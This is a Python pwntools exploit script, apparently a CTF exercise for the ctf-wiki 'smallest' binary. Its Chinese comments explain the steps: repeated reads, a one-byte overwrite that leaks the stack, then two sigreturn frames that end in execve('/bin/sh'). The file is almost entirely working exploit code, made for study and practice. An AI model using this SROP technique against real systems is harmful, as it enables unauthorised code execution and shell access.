#!/usr/bin/env python3
"""高级选做 SROP：ctf-wiki 的 smallest（2016 360 春秋杯 srop）。

smallest 全部代码只有 6 条指令：
  0x4000b0 xor rax,rax / mov edx,0x400 / mov rsi,rsp / mov rdi,rax /
           syscall / ret
即 read(0, rsp, 0x400) 之后直接 ret，没有 libc、没有可复用的 gadget 库。
利用步骤：
  1. 送 p64(start)*3 控制返回地址，让程序在栈上反复 read；
  2. 送一个字节 0xb3，把返回地址的低字节改成 start+3（跳过 xor，rax=1），
     于是执行 write(1, rsp, 0x400)，泄露栈地址；
  3. 第一帧：read(0, stack, 0x400)，把第二段链写到已知的栈地址；
  4. 再读 15 字节使 rax=15，触发 rt_sigreturn；第二帧 rax=59、rdi 指向
     "/bin/sh"，syscall 即完成 execve("/bin/sh", 0, 0)。"""
import time

import common
from pwn import SigreturnFrame, constants, log, p64, u64

START = 0x4000B0        # 程序入口
SYSCALL_RET = 0x4000BE  # syscall; ret


def run():
    elf = common.load("smallest", arch="amd64")
    frame_size = len(bytes(SigreturnFrame()))   # 本机 pwntools 的 amd64 帧长度
    log.info("amd64 sigreturn frame = %d 字节", frame_size)
    io = common.spawn("smallest")

    # 1) 三个返回地址都写成 start，程序开始在我们的栈上循环 read
    io.send(p64(START) * 3)
    time.sleep(0.4)

    # 2) 单字节把返回地址改成 start+3 -> write(1, rsp, 0x400) 泄露栈
    io.send(b"\xb3")
    leak = io.recvn(0x400, timeout=3)
    stack = u64(leak[8:16])
    log.info("泄露 %d 字节，栈指针 stack = %#x", len(leak), stack)
    if stack >> 40 != 0x7F:
        raise RuntimeError(f"栈地址不合理：{stack:#x}")

    # 3) 第一帧：read(0, stack, 0x400)，返回后从 stack 开始取下一段链
    f1 = SigreturnFrame()
    f1.rax = constants.SYS_read
    f1.rdi = 0
    f1.rsi = stack
    f1.rdx = 0x400
    f1.rsp = stack
    f1.rip = SYSCALL_RET
    io.send(p64(START) + b"a" * 8 + bytes(f1))
    time.sleep(0.4)

    # 4) 15 字节读入使 rax=15，ret 到 syscall 触发 rt_sigreturn
    io.send(p64(SYSCALL_RET) + b"b" * 7)
    time.sleep(0.4)

    # 5) 第二帧：execve("/bin/sh", 0, 0)，"/bin/sh" 紧跟帧之后
    binsh = stack + 16 + frame_size
    f2 = SigreturnFrame()
    f2.rax = constants.SYS_execve
    f2.rdi = binsh
    f2.rsi = 0
    f2.rdx = 0
    f2.rsp = stack
    f2.rip = SYSCALL_RET
    stage2 = p64(START) + b"b" * 8 + bytes(f2) + b"/bin/sh\x00"
    log.info("第二段 %d 字节：execve(%#x = \"/bin/sh\")", len(stage2), binsh)
    io.send(stage2)
    time.sleep(0.4)
    io.send(p64(SYSCALL_RET) + b"b" * 7)

    common.pwned(io, "srop")


if __name__ == "__main__":
    common.run(run)
